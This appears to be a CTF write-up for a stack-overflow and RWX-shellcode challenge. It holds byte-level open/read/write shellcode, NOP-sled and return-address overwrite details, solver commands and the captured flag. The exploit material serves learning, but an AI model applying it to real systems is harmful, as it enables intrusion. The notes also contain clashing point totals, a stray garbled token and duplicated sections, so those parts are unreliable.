# Challenge 8 — Nordpolens æggejagt (hard, 860 pts, 8 solves)

Instance: `nordpolens-aeggejagt-30cf29aeb73dc257-ctf.challs.challenges-nc3ctf.dk:1337`
(instance id `30cf29aeb73dc257`, TLS 1.3, one IPv4 `5.222.44.27`).

Story: Nissen hid our gift in a "nisselandskab" somewhere in memory. We stuck a note
("kort") on it that we believe we can recognise.

Flag file on the target: `/opt/julemanden/hemmelige-gaver/nordpol/flag.txt`

## Observed protocol

Banner, sent unprompted on connect (raw text, not an HTTP response body):

```
========================
  Nordpolens Æggejægt
========================
Nisserne vil gemme alle gaverne i et stort nisselandskab.
Du får adressen hvor du skal starte. Resten er din egen æggejagt!

Nisselandskabet starter her: 0x7ffa6bf52000
Giv din gave til nissen (max 192 bytes):
```

- The base address is randomised per connection (ASLR): seen `0x7ffa6bf52000`,
  `0x7f3bbb07e000`.
- After the gift line the service asks for a second input:
  `Skriv en lille hilsen på kortet:` — the greeting written on the note.
- Some connections answer `HTTP/1.1 400 Bad Request` with
  `Content-Type: text/plain; charset=utf-8`, `Connection: close` instead of the banner.
  `GET / HTTP/1.1` also gives 400, so the reply is a Go `net/http` server. The two
  behaviours have not yet been separated (same IP, same port): still to determine
  whether the front end answers HTTP only after it has consumed the first line, or
  whether two different backends sit behind the host.

## Findings (reverse engineering, verified against the extracted binary)

`aeggejagt` is an ELF64 non-PIE, dynamically linked, unstripped binary. `main` at
`0x401683` does, in order:

1. `setvbuf` unbuffered on stdin/stdout/stderr.
2. `banner()` at `0x4011ff` - five `puts`, no prompt on the gift line.
3. `region = mmap(0, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)`
   - one **RWX** page (confirmed with strace).
4. Fill loop at `0x401740`: `region[i] = (7*i + 19) & 0xff` for `i` in `[0, 0xfff]`.
   Byte value depends only on `i mod 256`, so there are only 256 distinct instruction
   slides; which one you get is fixed by the entry offset.
5. `printf("Nisselandskabet starter her: %p\n", region)` - leaks the base per connection.
6. `getrandom(&u64, 8, 0)` at `0x4017ae`, then `slot` at `0x4017cd`:
   `mul` by `0x8fae0ebb9902bc71` keeping the **high** 64 bits, `shr $0xb`, `imul 0xe41`,
   subtract from the original value and add `0x100`. That whole sequence is exactly
   `slot = seed % 0xe41 + 0x100`, i.e. 3649 equally likely slots in `[0x100, 0xf41)`.
   Verified with gdb: seed `0x12345` -> slot `0x731`, seed `0xdeadbeef` -> slot `0x921`.
7. `read(0, region + slot, 0xc0)` - the 192-byte gift lands at the random slot.
8. `julefred()` at `0x401261`: `sigaction(31=SIGSYS, 0x401238)`,
   `prctl(PR_SET_NO_NEW_PRIVS)`, `prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, ...)` with a
   22-entry filter whose default action is `RET 0` (ALLOW), so the sandbox is permissive.
9. `collect_note()` at `0x40163f`: `puts("Skriv en lille hilsen på kortet:")`, `fflush`,
   then **`read(0, rbp-0x8, 0x48)`** - 72 bytes into an 8-byte stack slot, so it overwrites
   the saved `rbp` and then the return address; afterwards `close(0)` frees fd 0 for our
   `open`. `main` then prints the two closing lines and returns.

So the card layout is: 8 bytes payload, 8 bytes saved `rbp`, 8-byte return address at
**card bytes 16..23**. Returning into the RWX page executes the pattern as a forward slide;
the gift is a NOP sled with the shellcode at its tail, so a slide that enters the sled runs
the shellcode.

## Shellcode (verified: prints the flag through the extracted binary)

Layout inside the 192-byte gift: `[NOP sled][jmp+body][path][NUL]`, total 188 bytes with the
47-character target path. The body is entered by a short `jmp` from the sled end and returns
to the sled+2 with a `call`, so the `call` pushes the address of the inline path and the
first `pop rdi` picks it up:

```
eb <disp1>            jmp  short to the body          (disp1 = backStart - (sledLen+2))
5f                    pop  rdi                        -> rdi = &path
4c 8d 67 <len+1>      lea  r12, [rdi+len+1]           -> read buffer just past the NUL
31 f6                 xor  esi, esi                   -> O_RDONLY
31 c0 / 99 / b8 02 00 00 00 / 0f 05                   -> open(path) (fd 0: stdin was closed)
48 89 c7              mov  rdi, rax                   -> fd
4c 89 e6              mov  rsi, r12                   -> buffer (NOT 49 89 e6 / 49 8b ec)
ba 78 00 00 00 / 31 c0 / 0f 05                         -> read(fd, buf, 120)
48 89 c2              mov  rdx, rax                   -> n
bf 01 00 00 00 / b8 01 00 00 00 / 0f 05                -> write(1, buf, n)
b8 3c 00 00 00 / bf 07 00 00 00 / 0f 05                -> exit(7): exit status 7 marks a hit
e8 <disp2 rel32>      call back onto the pop rdi       (disp2 = (sledLen+2) - (backStart+5))
<path><NUL>
```

Three register-encoding traps found the hard way: `open` needs the path in **rdi** (not
`pop rsi`), the read buffer has to be parked in **r12** before `rdi` is reused for the fd,
and `mov rsi, r12` encodes as `4c 89 e6`.

## Offline oracle

`bin/aeggert-h <gift.bin> <slot> <entry>` (`tmp/aeggert-c/harness.c` + `tramp.S`) mmaps one
RWX page, fills it with the `7i+19` pattern, copies the dumped gift to `slot` and jumps to
`entry`. `bin/aeggert -dump <file> -path <p>` writes the exact gift bytes, so the harness is
a byte-exact replay of the service. It runs in milliseconds, which makes a full
entry x slot coverage map cheap. `bin/aeggert -local <bin> -covmap` measures the same thing
against the real binary using the exit status 7 marker.

Measured coverage: every entry offset reaches roughly 100 of the 3649 slots (~3%), so a
single entry needs about 35 reconnects before the roll lands inside its sled.

## Transport

One TCP+TLS endpoint on port 1337 (TLS 1.3, no certificate verification needed).
`openssl s_client -quiet` reliably gets the line protocol; Go's `crypto/tls` can hang on the
same handshake, so the solver offers `-openssl` which drives `openssl s_client -connect`.

## Solve

`./bin/aeggert -host <instance>:1337 -openssl -entry 0x230 -tries 400 -parallel 16` hit on
try 108 and printed:

```
NC3{en_dygtig_aeggejaeger_finder_sin_gave_paa_heapen}
```

Accepted by CTFd for challenge id 25 (834 points, first 10 solves, 485动态 points at
submission). Two things were needed to get there after the shellcode itself worked in the
harness:

1. `mov rsi, r12` must be `4c 89 e6`; the earlier `49 89 e6` / `49 8b ec` encodings moved
   the wrong registers, so `read` used a NULL buffer.
2. The read buffer has to sit **after** the inline path (`lea r12,[rdi+len+1]`), not inside
   the NOP sled, otherwise the flag text overwrites the sled bytes the slide is about to
   execute.

With those fixed, a single fixed entry offset was enough: reconnecting re-rolls `slot`, and
~100 of the 3649 slots make the slide enter the sled, so the win is a geometric trial with
mean ~35 attempts.

## Tools

- `challenges/Nordpolens_æggejagt/solver/aeggert/main.go` → `bin/aeggert` - the solver and
  oracle. Flags: `-host`, `-local`, `-openssl`, `-preload`, `-path`, `-entry`, `-slot`,
  `-tries`, `-covmap`, `-estride`, `-parallel`, `-v`, `-dump`.
  Build from the `æ`-free mirror: `cp "challenges/Nordpolens_æggejagt/solver/aeggert/main.go"
  tmp/aeggert/main.go && GOPROXY=off go build -o bin/aeggert ./tmp/aeggert`.
- `challenges/Nordpolens_æggejagt/solver/{harness.c,harness2.c,tramp.S,fake.c}` →
  `bin/aeggert-h`, `bin/aeggert-h2`, `bin/eggseed.so`. `fake.c` needs
  `__asm__(".symver egg_getrandom,getrandom@GLIBC_2.25")` to interpose the versioned glibc
  symbol; without it the slot stays random.

## Tools

- `tmp/np8/main.go` → `bin/np8` — raw TLS client: `-gift`, `-card`, `-raw`, `-w`,
  `-quiet`, `-timeout`. Reads until the socket goes quiet.
- `tmp/np8s/main.go` → `bin/np8s` — step client: `-steps 'a;b;c'` writes each step and
  prints the reply; `-hex`, prints negotiated TLS version, peer and cipher.
- `tmp/np8c/main.go` → `bin/np8c` — HTTP/1.1 client with a cookie jar (`-url`, `-path`,
  `-gift`, `-card`, `-fields`, `-get`, `-header`, `-cookie`).

## Findings

- (to fill in)
